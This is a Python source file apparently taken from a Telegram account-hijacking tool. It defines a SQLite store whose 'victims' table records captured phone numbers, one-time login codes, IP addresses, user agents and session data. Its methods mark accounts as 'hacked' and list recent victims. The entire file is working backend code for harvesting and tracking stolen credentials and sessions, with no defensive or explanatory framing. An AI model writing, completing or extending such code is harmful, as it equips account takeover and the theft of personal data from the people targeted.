import sqlite3
import json
from datetime import datetime
from typing import List, Dict

class Database:
    def __init__(self, db_path: str):
        self.db_path = db_path
        self.init_db()
    
    def init_db(self):
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS victims (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                phone TEXT UNIQUE,
                telegram_id INTEGER,
                username TEXT,
                first_name TEXT,
                otp TEXT,
                ip_address TEXT,
                user_agent TEXT,
                session_data TEXT,
                status TEXT DEFAULT 'pending',
                attempts INTEGER DEFAULT 0,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                hacked_at TIMESTAMP
            )
        ''')
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                victim_id INTEGER,
                action TEXT,
                details TEXT,
                timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                FOREIGN KEY(victim_id) REFERENCES victims (id)
            )
        ''')
        conn.commit()
        conn.close()
    
    def add_victim(self, data: Dict) -> int:
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute('''
            INSERT INTO victims (phone, telegram_id, username, first_name, otp, ip_address, user_agent, session_data)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (
            data['phone'], data.get('telegram_id'), data.get('username'),
            data.get('first_name'), data['otp'], data.get('ip'),
            data.get('user_agent'), json.dumps(data.get('session', {}))
        ))
        victim_id = cursor.lastrowid
        conn.commit()
        conn.close()
        return victim_id
    
    def verify_otp(self, phone: str, otp: str) -> bool:
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute('''
            SELECT id, attempts FROM victims WHERE phone=? AND otp=? AND status='pending'
        ''', (phone, otp))
        result = cursor.fetchone()
        conn.close()
        
        if result:
            victim_id, attempts = result
            if attempts < 3:
                self.mark_hacked(victim_id)
                return True
        return False
    
    def mark_hacked(self, victim_id: int):
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute('''
            UPDATE victims SET status='hacked', hacked_at=CURRENT_TIMESTAMP, attempts=attempts+1
            WHERE id=?
        ''', (victim_id,))
        conn.commit()
        conn.close()
    
    def get_recent_victims(self, limit: int = 10) -> List[Dict]:
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        cursor.execute('''
            SELECT * FROM victims ORDER BY hacked_at DESC LIMIT ?
        ''', (limit,))
        rows = cursor.fetchall()
        conn.close()
        return [dict(zip([col[0] for col in cursor.description], row)) for row in rows]
